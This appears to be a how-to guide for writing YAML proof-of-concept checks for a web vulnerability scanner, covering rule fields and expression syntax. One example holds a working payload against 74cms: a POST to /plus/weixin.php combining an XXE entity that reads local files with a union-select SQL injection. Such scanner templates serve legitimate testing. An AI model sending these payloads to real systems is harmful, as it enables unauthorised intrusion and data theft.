# POC Writing Guide

## Basic POC Structure
POCs are written in YAML format with the following basic structure:
```yaml
cve-id: CVE-2024-6842
rules:
- method: GET
  path: /api/setup-complete
  expression: 'response.body.bcontains(b"AuthToken\":true") && response.body.bcontains(b"ApiKey\":true")
    && response.status ==  200 '
severity: high
type: sensitiveinfoleak
```
if there is no cve id, use component-type as cve-id
```yaml
cve-id: 74cms-sqli-1
set:  
  rand: randomInt(200000000, 210000000)
rules:
  - method: POST
    path: /plus/weixin.php?signature=da39a3ee5e6b4b0d3255bfef95601890afd80709\xc3\x97tamp=&nonce=
    headers:
      Content-Type: 'text/xml'
    body: <?xml version="1.0" encoding="utf-8"?><!DOCTYPE copyright [<!ENTITY test SYSTEM "file:///">]><xml><ToUserName>&test;</ToUserName><FromUserName>1111</FromUserName><MsgType>123</MsgType><FuncFlag>3</FuncFlag><Content>1%' union select md5({{rand}})#</Content></xml>
    follow_redirects: false
    expression: |
      response.body.bcontains(bytes(md5(string(rand))))
severity:
  medium
type: 
  sqli
```

## Core Fields
- `name`: POC name, should include component name and vulnerability type
- `type`: Vulnerability type (e.g., rce, sqli, xss)
- `cveid`: CVE ID (if applicable)
- `severity`: Vulnerability severity level
- `rules`: List of detection rules

## Rule Writing
Each rule can include the following fields:
- `method`: HTTP request method
- `path`: Request path
- `headers`: Custom HTTP headers
- `body`: POST request body
- `follow_redirects`: Whether to follow redirects (true/false)
- `expression`: Vulnerability detection expression

## Expression Syntax
Expressions support the following operations:

### Response Properties
- `response.status`: HTTP status code
- `response.body`: Response body content
- `response.content_type`: Content-Type header
- `response.headers`: Response headers

### String Operations
- `bcontains(b"string")`: Binary content contains
- `contains("string")`: String contains
- `startsWith("prefix")`: String prefix match
- `endsWith("suffix")`: String suffix match

### Variable Operations
Use the `set` keyword to set variables:
